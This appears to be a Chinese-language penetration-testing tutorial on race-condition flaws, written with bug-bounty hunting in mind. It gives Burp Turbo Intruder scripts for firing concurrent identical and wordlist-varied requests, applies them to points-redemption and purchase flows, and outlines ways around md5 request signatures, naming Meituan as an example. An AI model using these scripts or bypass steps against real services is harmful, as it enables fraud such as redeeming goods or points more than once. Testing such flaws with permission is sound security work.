---
title: "并发漏洞-条件竞争"
description: "纵向并发、横向并发、多参数并发三种条件竞争打法，以及遇到 md5 签名校验时的三种 hash 签名绕过思路，附 Turbo Intruder 脚本。"
pubDate: 2026-12-19
category: shentou-shizhan
tags: ["并发", "条件竞争", "Turbo Intruder", "签名绕过"]
draft: false
---

## 纵向并发

纵向并发就是对同一个数据包进行并发，不需要修改任何内容，bp中使用Turbo intruder插件的
race.py并发脚本，新版本的插件这个脚本似乎被合并了，想要使用可以使用以下代码创建脚本导入使用。
```
def queueRequests(target, wordlists):

    engine = RequestEngine(endpoint=target.endpoint,

               concurrentConnections=30,

               requestsPerConnection=100,

               pipeline=False

                   )

    for i in range(30):

    engine.queue(target.req, target.baseInput, gate='race1')

    engine.openGate('race1')

    engine.complete(timeout=60)

  

def handleResponse(req, interesting):

    table.add(req)
```

![图 1](/images/bingfa-loudong-tiaojian-jingzheng/img-01.webp)

## 横向并发

横向并发就是通过修改物品参数，在同一时间发不同的数据包，
比如说在使用积分兑换商品时，我们兑换不同的商品查看商品的参数，假设商品参数的id=xxx
第一个商品是id=1，第二个是id=2，第三个是id=3，以此类推，那我们可以写一个字典，比如说id.txt，然后将原先的参数id=1，数字删除，变成id=%s，再发送到Turbo intruder插件

![图 2](/images/bingfa-loudong-tiaojian-jingzheng/img-02.webp)

然后使用basic.py脚本进行横向并发

![图 3](/images/bingfa-loudong-tiaojian-jingzheng/img-03.webp)

## 多参数并发

实战可能会遇到下图这种需要双参数验证的

![图 4](/images/bingfa-loudong-tiaojian-jingzheng/img-04.webp)

这时候需要对两个参数都设%s

![图 5](/images/bingfa-loudong-tiaojian-jingzheng/img-05.webp)

然后写两本字典
并且使用双参数并发的脚本,代码中两个路径分别填不同字典的路径
 ```
 def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=5,
                           requestsPerConnection=100,
                           pipeline=False
                           )

    with open('/usr/share/dict/words') as f1, open('/usr/share/dict/american-english') as f2:
        words1 = f1.readlines()
        words2 = f2.readlines()

    num_words = min(len(words1), len(words2))

    for i in range(num_words):
        firstWord = words1[i].strip()
        secondWord = words2[i].strip()
        engine.queue(target.req, [firstWord, secondWord])

def handleResponse(req, interesting):
    if req.status != 404:
        table.add(req)

 ```

## hash签名绕过

在挖企业SRC时，会遇到参数加密的情况，后端会进行md5哈希校验，比如说美团，有以下三种方式绕过：

1.横向并发，id 进行遍历，有 sign 签名，可以找到签名的加密方式，进行对任意 id 进行 hash 签名，最终写出以下的字典，然后进行并发：  
?id=12345&sign=adsfasgig5h5fg51hs5d1fhfj  
?id=12346&sign=xcdasdasgig5h5fg51hs5d1  
?id=12347&sign=sasdadgig5h5fg51hs5d1fhfj  
?id=12348&sign=pdsfasgig5h5fg51hsfbvngn  
?id=12349&sign=htstfasgig5h5fg51hs5d1fhfj  

2.横向并发，id 进行遍历，有 sign 签名，如果不需要遍历(id 范围有限)，只能已经有的目标进行并发，可以把每一个需要并发的商品的数据包抓下来，利用他们自己生成的签名，拿下 id=12345&sign=adsfasgig5h5fg51hs5d1fhfj 这部分内容，然后把包放掉，最后形成字典，进行并发。

3、多个数据包，组的形式并发。  
点加号

![图 6](/images/bingfa-loudong-tiaojian-jingzheng/img-06.webp)

创建新的组

![图 7](/images/bingfa-loudong-tiaojian-jingzheng/img-07.webp)

![图 8](/images/bingfa-loudong-tiaojian-jingzheng/img-08.webp)

选择并行发送组

![图 9](/images/bingfa-loudong-tiaojian-jingzheng/img-09.webp)
